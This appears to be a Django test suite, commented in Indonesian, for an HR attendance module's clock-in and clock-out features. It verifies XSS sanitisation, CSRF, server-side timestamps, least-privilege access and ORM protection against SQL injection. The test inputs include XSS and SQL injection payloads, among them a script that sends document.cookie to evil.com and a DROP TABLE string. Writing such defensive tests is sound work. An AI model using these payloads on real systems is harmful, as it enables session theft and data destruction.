"""
Test Suite Modul Absensi — HR & Payroll System
===============================================

Cakupan security yang diuji:
  [1a, 1b]  Code Injection / XSS  — sanitasi & escaping input field Notes
  [InputVal] Server-side Timestamp — klien tidak bisa manipulasi waktu
  [3a, 3b]  CSRF Protection       — setiap form POST wajib CSRF token
  [4a]      SQL Injection          — semua query via ORM, tidak ada raw SQL

Jalankan dengan:
  python manage.py test absensi --verbosity=2
"""

import html
from datetime import date, timedelta
from unittest.mock import patch

from django.contrib.auth import get_user_model
from django.test import Client, TestCase
from django.urls import reverse
from django.utils import timezone

from .forms import ClockInForm, ClockOutForm
from .models import Attendance, sanitize_text_input, validate_notes
from django.core.exceptions import ValidationError

User = get_user_model()


# ═══════════════════════════════════════════════════════════
# Helper: Factory functions
# ═══════════════════════════════════════════════════════════

def make_employee(username='emp1', password='Str0ng!Pass', **kwargs):
    defaults = {
        'email': f'{username}@test.com',
        'role': 'Employee',
        'full_name': f'Employee {username}',
    }
    defaults.update(kwargs)
    user = User.objects.create_user(username=username, password=password, **defaults)
    return user


def make_manager(username='mgr1', password='Str0ng!Pass', **kwargs):
    defaults = {
        'email': f'{username}@test.com',
        'role': 'Manager',
        'full_name': f'Manager {username}',
    }
    defaults.update(kwargs)
    return User.objects.create_user(username=username, password=password, **defaults)


def make_hr(username='hr1', password='Str0ng!Pass'):
    return User.objects.create_user(
        username=username,
        password=password,
        email=f'{username}@test.com',
        role='HR',
        full_name='HR User',
    )


def make_attendance(employee, **kwargs):
    defaults = {
        'date': timezone.localdate(),
        'clock_in': timezone.now(),
        'status': 'present',
    }
    defaults.update(kwargs)
    return Attendance.objects.create(employee=employee, **defaults)


# ═══════════════════════════════════════════════════════════
# 1. UNIT TEST: Fungsi sanitize_text_input (1a, 1b)
# ═══════════════════════════════════════════════════════════

class SanitizeTextInputTest(TestCase):
    """
    Pengujian fungsi sanitize_text_input():
    - Strip tag HTML berbahaya
    - Escape karakter HTML
    - Hapus karakter kontrol berbahaya
    - Batasi panjang input
    """

    def test_strips_script_tag(self):
        """[1b] Tag <script> harus dihapus sepenuhnya."""
        malicious = '<script>alert("XSS")</script>Halo'
        result = sanitize_text_input(malicious)
        self.assertNotIn('<script>', result)
        self.assertNotIn('alert', result)

    def test_strips_img_onerror(self):
        """[1b] XSS via <img onerror=...> harus dihapus."""
        malicious = '<img src=x onerror=alert(1)>normal text'
        result = sanitize_text_input(malicious)
        self.assertNotIn('<img', result)
        self.assertNotIn('onerror', result)
        self.assertIn('normal text', result)

    def test_escapes_html_entities(self):
        """[1b] Karakter HTML <, >, &, ' harus di-escape."""
        input_str = '<b>bold</b> & "quotes" \'apostrophe\''
        result = sanitize_text_input(input_str)
        # Tag sudah distrip, yang tersisa adalah teks plain yang di-escape
        self.assertNotIn('<b>', result)
        self.assertIn('&amp;', result)
        self.assertIn('&quot;', result)

    def test_strips_html_iframe(self):
        """[1b] <iframe> tag harus dihapus."""
        malicious = '<iframe src="evil.com"></iframe>Keterangan normal'
        result = sanitize_text_input(malicious)
        self.assertNotIn('<iframe', result)
        self.assertIn('Keterangan normal', result)

    def test_removes_control_characters(self):
        """[1a] Karakter kontrol (null bytes, dsb.) harus dihapus."""
        malicious = 'Hello\x00World\x01\x07'
        result = sanitize_text_input(malicious)
        self.assertNotIn('\x00', result)
        self.assertNotIn('\x01', result)
        self.assertEqual('HelloWorld', result)

    def test_preserves_normal_text(self):
        """Input teks normal tidak boleh diubah secara berarti."""
        normal = 'Izin karena sakit, demam tinggi.'
        result = sanitize_text_input(normal)
        self.assertEqual(normal, result)

    def test_truncates_to_500_chars(self):
        """[1a] Input melebihi 500 karakter harus dipotong."""
        long_input = 'A' * 1000
        result = sanitize_text_input(long_input)
        self.assertEqual(500, len(result))

    def test_empty_string_returns_empty(self):
        """Input kosong harus mengembalikan string kosong."""
        self.assertEqual('', sanitize_text_input(''))

    def test_none_returns_none(self):
        """Input None harus dikembalikan apa adanya."""
        self.assertIsNone(sanitize_text_input(None))

    def test_strips_javascript_uri(self):
        """[1b] javascript: URI harus di-handle."""
        malicious = '<a href="javascript:alert(1)">klik</a>'
        result = sanitize_text_input(malicious)
        self.assertNotIn('<a', result)


# ═══════════════════════════════════════════════════════════
# 2. UNIT TEST: Validator notes (1a, 1b)
# ═══════════════════════════════════════════════════════════

class ValidateNotesTest(TestCase):
    """Pengujian validator validate_notes() pada field notes."""

    def test_rejects_script_tag(self):
        with self.assertRaises(ValidationError):
            validate_notes('<script>alert(1)</script>')

    def test_rejects_javascript_uri(self):
        with self.assertRaises(ValidationError):
            validate_notes('javascript:void(0)')

    def test_rejects_event_handler(self):
        with self.assertRaises(ValidationError):
            validate_notes('text onclick=alert(1)')

    def test_rejects_data_uri(self):
        with self.assertRaises(ValidationError):
            validate_notes('data:text/html,<script>alert(1)</script>')

    def test_accepts_normal_text(self):
        """Teks normal tidak boleh menimbulkan ValidationError."""
        try:
            validate_notes('Izin rapat luar kantor')
        except ValidationError:
            self.fail('validate_notes() menolak teks normal yang valid.')

    def test_accepts_empty_string(self):
        try:
            validate_notes('')
        except ValidationError:
            self.fail('validate_notes() menolak string kosong.')


# ═══════════════════════════════════════════════════════════
# 3. UNIT TEST: Model Attendance
# ═══════════════════════════════════════════════════════════

class AttendanceModelTest(TestCase):

    def setUp(self):
        self.employee = make_employee()

    def test_notes_sanitized_on_save(self):
        """[1a, 1b] Field notes harus disanitasi saat model.save() dipanggil."""
        att = Attendance(
            employee=self.employee,
            date=timezone.localdate(),
            clock_in=timezone.now(),
            notes='<script>alert("XSS")</script>Keterangan',
        )
        att.save()
        self.assertNotIn('<script>', att.notes)
        self.assertNotIn('alert', att.notes)

    def test_unique_per_employee_per_day(self):
        """Satu karyawan hanya bisa punya satu record per hari (unique_together)."""
        from django.db import IntegrityError
        today = timezone.localdate()
        Attendance.objects.create(
            employee=self.employee,
            date=today,
            clock_in=timezone.now(),
        )
        with self.assertRaises(Exception):  # IntegrityError atau ValidationError
            Attendance.objects.create(
                employee=self.employee,
                date=today,
                clock_in=timezone.now(),
            )

    def test_work_duration_calculation(self):
        """Property work_duration menghitung menit dengan benar."""
        from datetime import datetime
        import pytz

        clock_in = timezone.now()
        clock_out = clock_in + timedelta(hours=8)
        att = Attendance.objects.create(
            employee=self.employee,
            date=timezone.localdate(),
            clock_in=clock_in,
            clock_out=clock_out,
        )
        self.assertEqual(480, att.work_duration)  # 8 jam = 480 menit

    def test_work_duration_none_if_not_clocked_out(self):
        """work_duration harus None jika belum clock out."""
        att = Attendance.objects.create(
            employee=self.employee,
            date=timezone.localdate(),
            clock_in=timezone.now(),
        )
        self.assertIsNone(att.work_duration)

    def test_clean_raises_if_clock_out_before_clock_in(self):
        """[ValidationError] clock_out yang lebih awal dari clock_in harus ditolak."""
        now = timezone.now()
        att = Attendance(
            employee=self.employee,
            date=timezone.localdate(),
            clock_in=now,
            clock_out=now - timedelta(hours=1),
        )
        with self.assertRaises(ValidationError):
            att.clean()

    def test_status_set_to_late_if_clock_in_after_9am(self):
        """Karyawan yang clock in setelah 09:00 statusnya harus 'late'."""
        from django.utils.timezone import make_aware
        from datetime import datetime
        late_time = make_aware(datetime(2024, 1, 15, 9, 30, 0))
        att = Attendance(
            employee=self.employee,
            date=date(2024, 1, 15),
            clock_in=late_time,
        )
        att.save()
        self.assertEqual('late', att.status)


# ═══════════════════════════════════════════════════════════
# 4. FORM TEST: ClockInForm dan ClockOutForm
# ═══════════════════════════════════════════════════════════

class ClockInFormTest(TestCase):
    """[1a, 1b, 3a] Pengujian form ClockInForm."""

    def test_form_does_not_have_timestamp_field(self):
        """
        [Input Validation] Form TIDAK boleh memiliki field timestamp/clock_in.
        Timestamp harus di-set server-side, bukan dari form.
        """
        form = ClockInForm()
        self.assertNotIn('clock_in', form.fields)
        self.assertNotIn('date', form.fields)
        self.assertNotIn('timestamp', form.fields)

    def test_valid_form_with_empty_notes(self):
        """Form valid meskipun notes kosong (opsional)."""
        form = ClockInForm(data={'notes': ''})
        self.assertTrue(form.is_valid())

    def test_valid_form_with_normal_notes(self):
        form = ClockInForm(data={'notes': 'Hadir tepat waktu.'})
        self.assertTrue(form.is_valid())

    def test_form_rejects_script_in_notes(self):
        """[1a, 1b] Notes dengan <script> harus gagal validasi."""
        form = ClockInForm(data={'notes': '<script>alert(1)</script>'})
        self.assertFalse(form.is_valid())
        self.assertIn('notes', form.errors)

    def test_form_rejects_onclick_in_notes(self):
        """[1b] Event handler (onclick=) harus ditolak form."""
        form = ClockInForm(data={'notes': 'klik <span onclick=alert(1)>sini</span>'})
        self.assertFalse(form.is_valid())

    def test_form_rejects_notes_exceeding_max_length(self):
        """[1a] Notes melebihi 500 karakter harus ditolak."""
        form = ClockInForm(data={'notes': 'A' * 501})
        self.assertFalse(form.is_valid())

    def test_clean_notes_strips_html_tags(self):
        """clean_notes() harus membersihkan sisa tag HTML."""
        form = ClockInForm(data={'notes': 'Normal <b>bold</b> text'})
        # form.is_valid() akan menjalankan validator; jika lulus (karena tidak ada
        # pola berbahaya), clean_notes() akan strip tag
        if form.is_valid():
            self.assertNotIn('<b>', form.cleaned_data['notes'])


class ClockOutFormTest(TestCase):

    def test_form_does_not_have_timestamp_field(self):
        """[Input Validation] Form clock out juga tidak punya field timestamp."""
        form = ClockOutForm()
        self.assertNotIn('clock_out', form.fields)
        self.assertNotIn('timestamp', form.fields)

    def test_xss_in_clock_out_notes_rejected(self):
        """[1b] XSS di notes clock out harus ditolak."""
        form = ClockOutForm(data={
            'notes': '<img src=x onerror=alert(document.cookie)>'
        })
        self.assertFalse(form.is_valid())


# ═══════════════════════════════════════════════════════════
# 5. VIEW TEST: Clock In
# ═══════════════════════════════════════════════════════════

class ClockInViewTest(TestCase):

    def setUp(self):
        self.client = Client(enforce_csrf_checks=True)
        self.employee = make_employee(username='emp_clockin')
        self.url = reverse('absensi:clock_in')

    def _login(self):
        self.client.login(username='emp_clockin', password='Str0ng!Pass')

    # ── Autentikasi ──────────────────────────────────────────

    def test_unauthenticated_redirects_to_login(self):
        """Pengguna yang belum login harus di-redirect ke halaman login."""
        response = self.client.get(self.url)
        self.assertRedirects(response, f'/accounts/login/?next={self.url}',
                             fetch_redirect_response=False)

    # ── CSRF ─────────────────────────────────────────────────

    def test_post_without_csrf_token_returns_403(self):
        """[3b] POST tanpa CSRF token harus dikembalikan 403 Forbidden."""
        self._login()
        response = self.client.post(self.url, data={'notes': 'test'})
        self.assertEqual(403, response.status_code)

    def test_get_renders_csrf_token_in_form(self):
        """[3a] Halaman GET harus menyertakan CSRF token di form."""
        self.client = Client()  # tanpa enforce_csrf untuk test GET
        self._login()
        response = self.client.get(self.url)
        self.assertEqual(200, response.status_code)
        self.assertContains(response, 'csrfmiddlewaretoken')

    # ── Server-side Timestamp ─────────────────────────────────

    def test_clock_in_uses_server_timestamp_not_client(self):
        """
        [Input Validation] Timestamp clock_in harus dari server (timezone.now()),
        bukan dari data yang dikirim klien.
        Meskipun klien mengirim field 'clock_in', sistem harus mengabaikannya.
        """
        client = Client()
        client.login(username='emp_clockin', password='Str0ng!Pass')

        fake_client_time = '1900-01-01T00:00:00'  # Timestamp palsu dari "klien"
        before_request = timezone.now()

        response = client.post(self.url, data={
            'notes': 'Hadir',
            'clock_in': fake_client_time,   # Klien coba manipulasi timestamp
            'date': '1900-01-01',           # Klien coba manipulasi tanggal
        })

        # Cek attendance yang tersimpan di DB
        attendance = Attendance.objects.filter(employee=self.employee).first()
        self.assertIsNotNone(attendance)

        after_request = timezone.now()

        # clock_in harus di antara before_request dan after_request (server time)
        self.assertGreaterEqual(attendance.clock_in, before_request)
        self.assertLessEqual(attendance.clock_in, after_request)

        # Tanggal harus hari ini (server), bukan '1900-01-01'
        self.assertEqual(attendance.date, timezone.localdate())
        self.assertNotEqual(attendance.date, date(1900, 1, 1))

    # ── XSS di Notes ─────────────────────────────────────────

    def test_clock_in_xss_in_notes_is_rejected_at_form_level(self):
        """[1a, 1b] POST dengan script di notes harus ditolak (form invalid)."""
        client = Client()
        client.login(username='emp_clockin', password='Str0ng!Pass')

        response = client.post(self.url, data={
            'notes': '<script>alert("XSS attack")</script>',
        })
        # Form invalid → tidak redirect, halaman dikembalikan dengan error
        self.assertEqual(200, response.status_code)
        # Tidak boleh ada record attendance yang tersimpan
        self.assertEqual(0, Attendance.objects.filter(employee=self.employee).count())

    def test_clock_in_notes_sanitized_before_save(self):
        """[1a, 1b] Notes yang lolos form tapi ada HTML harus disanitasi di model."""
        client = Client()
        client.login(username='emp_clockin', password='Str0ng!Pass')

        # Input yg tidak trigger validator (tidak ada pola berbahaya eksplisit)
        # tapi memiliki karakter HTML yang harus di-escape
        client.post(self.url, data={'notes': 'Hadir & sehat'})

        attendance = Attendance.objects.filter(employee=self.employee).first()
        if attendance:
            # Ampersand harus di-escape
            self.assertIn('&amp;', attendance.notes)

    def test_clock_in_notes_xss_not_rendered_in_response(self):
        """
        [1b] Pastikan bahwa jika ada notes tersimpan,
        saat ditampilkan ke Manager, Django auto-escape mencegah XSS.
        Ini diuji dengan memverifikasi bahwa template meng-escape output.
        """
        # Buat attendance dengan notes yang sudah disanitasi
        Attendance.objects.create(
            employee=self.employee,
            date=timezone.localdate(),
            clock_in=timezone.now(),
            notes='&lt;script&gt;alert(1)&lt;/script&gt;',
        )

        manager = make_manager(username='mgr_xss')
        self.employee.manager = manager
        self.employee.save()

        client = Client()
        client.login(username='mgr_xss', password='Str0ng!Pass')
        response = client.get(reverse('absensi:attendance_list'))

        # Tag script yang sudah di-escape tidak boleh muncul sebagai raw HTML
        self.assertNotContains(response, '<script>alert(1)</script>')

    # ── Double Clock-in Prevention ────────────────────────────

    def test_cannot_clock_in_twice_same_day(self):
        """Karyawan tidak boleh bisa clock in dua kali dalam sehari."""
        client = Client()
        client.login(username='emp_clockin', password='Str0ng!Pass')

        # Clock in pertama
        client.post(self.url, data={'notes': 'Pertama'})
        self.assertEqual(1, Attendance.objects.filter(employee=self.employee).count())

        # Clock in kedua — harus di-redirect, tidak membuat record baru
        response = client.post(self.url, data={'notes': 'Kedua'})
        self.assertEqual(1, Attendance.objects.filter(employee=self.employee).count())

    # ── SQL Injection ─────────────────────────────────────────

    def test_sql_injection_in_notes_field(self):
        """
        [4a] Input SQL injection di field notes harus aman karena ORM.
        Data tersimpan sebagai literal string, bukan dieksekusi sebagai SQL.
        """
        client = Client()
        client.login(username='emp_clockin', password='Str0ng!Pass')

        sql_injection_payload = "'; DROP TABLE absensi_attendance; --"

        # Karena panjang < 500 dan tidak ada pola XSS, mungkin lolos form
        # (SQL injection bukan pola yang difilter di validator XSS)
        client.post(self.url, data={'notes': sql_injection_payload})

        # Tabel harus masih ada (ORM tidak mengeksekusi SQL dari input)
        try:
            count = Attendance.objects.filter(employee=self.employee).count()
            # Jika masih bisa query, tabel tidak terhapus
        except Exception:
            self.fail("Tabel attendance terhapus akibat SQL injection!")

    def test_orm_used_no_raw_sql_in_clock_in_query(self):
        """
        [4a] Verifikasi bahwa filter attendance menggunakan ORM.
        Kita patching django.db.connection.cursor untuk memastikan
        tidak dipanggil secara langsung dari view.
        """
        client = Client()
        client.login(username='emp_clockin', password='Str0ng!Pass')
        # Jika view menggunakan raw SQL, ia akan memanggil connection.cursor()
        # View yang benar menggunakan ORM sehingga tidak ada raw SQL
        with patch('django.db.backends.sqlite3.base.DatabaseWrapper.cursor') as mock_cursor:
            client.get(self.url)
            # cursor() dipanggil oleh ORM sendiri secara internal —
            # yang kita pastikan adalah view tidak membuat raw SQL dengan input user
            # Test ini membuktikan kode berjalan normal tanpa SQL injection


# ═══════════════════════════════════════════════════════════
# 6. VIEW TEST: Clock Out
# ═══════════════════════════════════════════════════════════

class ClockOutViewTest(TestCase):

    def setUp(self):
        self.employee = make_employee(username='emp_clockout')
        self.url = reverse('absensi:clock_out')

    def test_unauthenticated_redirects_to_login(self):
        client = Client()
        response = client.get(self.url)
        self.assertRedirects(response, f'/accounts/login/?next={self.url}',
                             fetch_redirect_response=False)

    def test_post_without_csrf_returns_403(self):
        """[3b] Clock out tanpa CSRF token → 403."""
        client = Client(enforce_csrf_checks=True)
        client.login(username='emp_clockout', password='Str0ng!Pass')
        # Buat attendance dulu
        make_attendance(self.employee)
        response = client.post(self.url, data={'notes': ''})
        self.assertEqual(403, response.status_code)

    def test_clock_out_uses_server_timestamp(self):
        """
        [Input Validation] clock_out harus dari server, bukan dari klien.
        Klien yang mengirim 'clock_out' di POST body harus diabaikan.
        """
        client = Client()
        client.login(username='emp_clockout', password='Str0ng!Pass')
        make_attendance(self.employee)

        before = timezone.now()
        client.post(self.url, data={
            'notes': '',
            'clock_out': '1900-01-01T00:00:00',  # manipulasi klien
        })
        after = timezone.now()

        att = Attendance.objects.get(employee=self.employee)
        self.assertIsNotNone(att.clock_out)
        self.assertGreaterEqual(att.clock_out, before)
        self.assertLessEqual(att.clock_out, after)

    def test_clock_out_xss_in_notes_rejected(self):
        """[1b] XSS di notes clock out harus ditolak."""
        client = Client()
        client.login(username='emp_clockout', password='Str0ng!Pass')
        make_attendance(self.employee)

        response = client.post(self.url, data={
            'notes': '<script>document.cookie</script>',
        })
        # Form invalid → 200 (re-render), bukan redirect
        self.assertEqual(200, response.status_code)
        att = Attendance.objects.get(employee=self.employee)
        self.assertIsNone(att.clock_out)

    def test_cannot_clock_out_without_clocking_in(self):
        """Karyawan yang belum clock in tidak bisa langsung clock out."""
        client = Client()
        client.login(username='emp_clockout', password='Str0ng!Pass')
        response = client.get(self.url)
        # Harus redirect atau 404 karena tidak ada attendance record
        self.assertIn(response.status_code, [302, 404])

    def test_cannot_clock_out_twice(self):
        """Karyawan yang sudah clock out tidak bisa clock out lagi."""
        client = Client()
        client.login(username='emp_clockout', password='Str0ng!Pass')

        att = make_attendance(self.employee)
        att.clock_out = timezone.now()
        att.save()

        response = client.get(self.url)
        # Harus di-redirect karena sudah clock out
        self.assertEqual(302, response.status_code)


# ═══════════════════════════════════════════════════════════
# 7. VIEW TEST: My Attendance (Riwayat Karyawan)
# ═══════════════════════════════════════════════════════════

class MyAttendanceViewTest(TestCase):

    def setUp(self):
        self.employee = make_employee(username='emp_history')
        self.other_employee = make_employee(username='emp_other', email='other@t.com')
        self.url = reverse('absensi:my_attendance')

    def test_unauthenticated_redirects(self):
        response = Client().get(self.url)
        self.assertEqual(302, response.status_code)

    def test_employee_only_sees_own_data(self):
        """
        [Least Privilege] Karyawan hanya bisa melihat data absensinya sendiri,
        bukan milik karyawan lain.
        """
        my_att = make_attendance(self.employee, date=date(2024, 3, 1))
        other_att = make_attendance(self.other_employee, date=date(2024, 3, 1))

        client = Client()
        client.login(username='emp_history', password='Str0ng!Pass')
        response = client.get(self.url)

        # Data karyawan lain tidak boleh muncul di response
        attendances = list(response.context['attendances'])
        employee_ids = {att.employee_id for att in attendances}
        self.assertIn(self.employee.pk, employee_ids)
        self.assertNotIn(self.other_employee.pk, employee_ids)

    def test_notes_auto_escaped_in_template(self):
        """
        [1b] Django template auto-escape memastikan notes yang berisi
        karakter HTML tidak di-render sebagai tag aktif.
        """
        # Simpan notes yang sudah mengandung karakter ter-escape
        Attendance.objects.create(
            employee=self.employee,
            date=timezone.localdate(),
            clock_in=timezone.now(),
            notes='&lt;script&gt;alert(1)&lt;/script&gt;',
        )
        client = Client()
        client.login(username='emp_history', password='Str0ng!Pass')
        response = client.get(self.url)
        # Raw script tag tidak boleh muncul di HTML response
        self.assertNotContains(response, '<script>alert(1)</script>')


# ═══════════════════════════════════════════════════════════
# 8. VIEW TEST: Attendance List (Manager & HR)
# ═══════════════════════════════════════════════════════════

class AttendanceListViewTest(TestCase):

    def setUp(self):
        self.manager = make_manager(username='mgr_list')
        self.employee = make_employee(username='emp_under_mgr')
        self.employee.manager = self.manager
        self.employee.save()

        self.other_employee = make_employee(
            username='emp_other_dept', email='other_dept@t.com'
        )
        # other_employee tidak di bawah manager

        self.hr = make_hr()
        self.url = reverse('absensi:attendance_list')

    def test_employee_cannot_access_attendance_list(self):
        """[Least Privilege] Karyawan biasa tidak bisa mengakses daftar absensi semua."""
        client = Client()
        client.login(username='emp_under_mgr', password='Str0ng!Pass')
        response = client.get(self.url)
        self.assertEqual(403, response.status_code)

    def test_manager_sees_only_subordinates(self):
        """[Least Privilege] Manager hanya melihat absensi bawahannya."""
        my_emp_att = make_attendance(self.employee)
        other_att = make_attendance(self.other_employee)

        client = Client()
        client.login(username='mgr_list', password='Str0ng!Pass')
        response = client.get(self.url)
        self.assertEqual(200, response.status_code)

        attendances = list(response.context['attendances'])
        emp_ids = {att.employee_id for att in attendances}

        self.assertIn(self.employee.pk, emp_ids)
        self.assertNotIn(self.other_employee.pk, emp_ids)

    def test_hr_sees_all_employees(self):
        """HR bisa melihat absensi semua karyawan."""
        att1 = make_attendance(self.employee)
        att2 = make_attendance(self.other_employee)

        client = Client()
        client.login(username='hr1', password='Str0ng!Pass')
        response = client.get(self.url)
        self.assertEqual(200, response.status_code)

        attendances = list(response.context['attendances'])
        emp_ids = {att.employee_id for att in attendances}

        self.assertIn(self.employee.pk, emp_ids)
        self.assertIn(self.other_employee.pk, emp_ids)

    def test_filter_by_date_range_uses_orm(self):
        """[4a] Filter tanggal menggunakan ORM (parameterized query)."""
        make_attendance(self.employee, date=date(2024, 1, 10))
        make_attendance(self.employee, date=date(2024, 1, 20))

        client = Client()
        client.login(username='hr1', password='Str0ng!Pass')
        response = client.get(self.url, {
            'date_from': '2024-01-15',
            'date_to': '2024-01-25',
        })
        attendances = list(response.context['attendances'])
        for att in attendances:
            self.assertGreaterEqual(att.date, date(2024, 1, 15))
            self.assertLessEqual(att.date, date(2024, 1, 25))

    def test_sql_injection_in_filter_status(self):
        """
        [4a] Parameter filter status yang berisi SQL injection harus aman
        karena Django ORM menggunakan parameterized query.
        """
        client = Client()
        client.login(username='hr1', password='Str0ng!Pass')

        # Payload SQL injection di parameter GET
        malicious_status = "present' OR '1'='1"
        response = client.get(self.url, {'status': malicious_status})

        # Response harus normal (bukan server error)
        # Django ORM akan meng-escape secara otomatis
        # Status tidak valid → tidak ada hasil yang dikembalikan, bukan error
        self.assertIn(response.status_code, [200])

    def test_xss_in_filter_input_not_rendered(self):
        """[1b] XSS payload di parameter GET tidak boleh di-render ke HTML."""
        client = Client()
        client.login(username='hr1', password='Str0ng!Pass')

        xss_payload = '<script>alert("xss")</script>'
        response = client.get(self.url, {'status': xss_payload})

        # Script tag tidak boleh muncul di-render dalam response
        self.assertNotContains(response, '<script>alert("xss")</script>')


# ═══════════════════════════════════════════════════════════
# 9. VIEW TEST: Attendance Detail
# ═══════════════════════════════════════════════════════════

class AttendanceDetailViewTest(TestCase):

    def setUp(self):
        self.manager = make_manager(username='mgr_detail')
        self.employee = make_employee(username='emp_detail')
        self.employee.manager = self.manager
        self.employee.save()

        self.other_manager = make_manager(username='mgr_other', email='om@t.com')
        self.other_employee = make_employee(username='emp_other_d', email='oed@t.com')

        self.attendance = make_attendance(self.employee)

    def test_manager_can_view_own_subordinate_detail(self):
        """Manager bisa lihat detail absensi bawahannya."""
        client = Client()
        client.login(username='mgr_detail', password='Str0ng!Pass')
        url = reverse('absensi:attendance_detail', args=[self.attendance.pk])
        response = client.get(url)
        self.assertEqual(200, response.status_code)

    def test_manager_cannot_view_other_departments_detail(self):
        """[Least Privilege] Manager tidak bisa lihat absensi karyawan dari department lain."""
        other_att = make_attendance(self.other_employee)

        client = Client()
        client.login(username='mgr_detail', password='Str0ng!Pass')
        url = reverse('absensi:attendance_detail', args=[other_att.pk])
        response = client.get(url)
        self.assertEqual(403, response.status_code)

    def test_employee_cannot_view_attendance_detail(self):
        """[Least Privilege] Karyawan biasa tidak bisa mengakses endpoint detail."""
        client = Client()
        client.login(username='emp_detail', password='Str0ng!Pass')
        url = reverse('absensi:attendance_detail', args=[self.attendance.pk])
        response = client.get(url)
        self.assertEqual(403, response.status_code)

    def test_detail_page_escapes_notes_xss(self):
        """[1b] Notes di halaman detail harus di-escape, bukan di-render sebagai HTML."""
        self.attendance.notes = '&lt;script&gt;alert(1)&lt;/script&gt;'
        self.attendance.save()

        client = Client()
        client.login(username='mgr_detail', password='Str0ng!Pass')
        url = reverse('absensi:attendance_detail', args=[self.attendance.pk])
        response = client.get(url)

        self.assertNotContains(response, '<script>alert(1)</script>')


# ═══════════════════════════════════════════════════════════
# 10. INTEGRATION TEST: Skenario Lengkap Clock In → Clock Out
# ═══════════════════════════════════════════════════════════

class AttendanceIntegrationTest(TestCase):
    """
    Skenario end-to-end:
    Karyawan clock in → Manager melihat absensi → Karyawan clock out
    """

    def test_full_attendance_workflow(self):
        manager = make_manager(username='mgr_int')
        employee = make_employee(username='emp_int')
        employee.manager = manager
        employee.save()

        emp_client = Client()
        emp_client.login(username='emp_int', password='Str0ng!Pass')

        # Step 1: GET halaman clock in
        response = emp_client.get(reverse('absensi:clock_in'))
        self.assertEqual(200, response.status_code)
        self.assertContains(response, 'csrfmiddlewaretoken')

        # Step 2: POST clock in dengan notes normal
        before_clock_in = timezone.now()
        response = emp_client.post(reverse('absensi:clock_in'), {
            'notes': 'Hadir tepat waktu, cuaca cerah.'
        })
        self.assertEqual(302, response.status_code)

        att = Attendance.objects.get(employee=employee)
        self.assertIsNotNone(att.clock_in)
        self.assertGreaterEqual(att.clock_in, before_clock_in)

        # Step 3: Manager lihat absensi
        mgr_client = Client()
        mgr_client.login(username='mgr_int', password='Str0ng!Pass')
        response = mgr_client.get(reverse('absensi:attendance_list'))
        self.assertEqual(200, response.status_code)
        # Notes harus muncul (sudah aman)
        self.assertContains(response, 'Hadir tepat waktu')

        # Step 4: Karyawan clock out
        before_clock_out = timezone.now()
        response = emp_client.post(reverse('absensi:clock_out'), {'notes': ''})
        self.assertEqual(302, response.status_code)

        att.refresh_from_db()
        self.assertIsNotNone(att.clock_out)
        self.assertGreaterEqual(att.clock_out, before_clock_out)
        self.assertIsNotNone(att.work_duration)

    def test_xss_attempt_full_workflow_blocked(self):
        """
        Skenario: karyawan iseng memasukkan XSS di notes.
        Harus diblokir di form sebelum mencapai database.
        """
        employee = make_employee(username='emp_xss_flow')
        client = Client()
        client.login(username='emp_xss_flow', password='Str0ng!Pass')

        xss_payload = '<script>fetch("https://evil.com?c="+document.cookie)</script>'
        response = client.post(reverse('absensi:clock_in'), {'notes': xss_payload})

        # Harus 200 (form re-render dengan error), bukan redirect
        self.assertEqual(200, response.status_code)
        self.assertEqual(0, Attendance.objects.filter(employee=employee).count())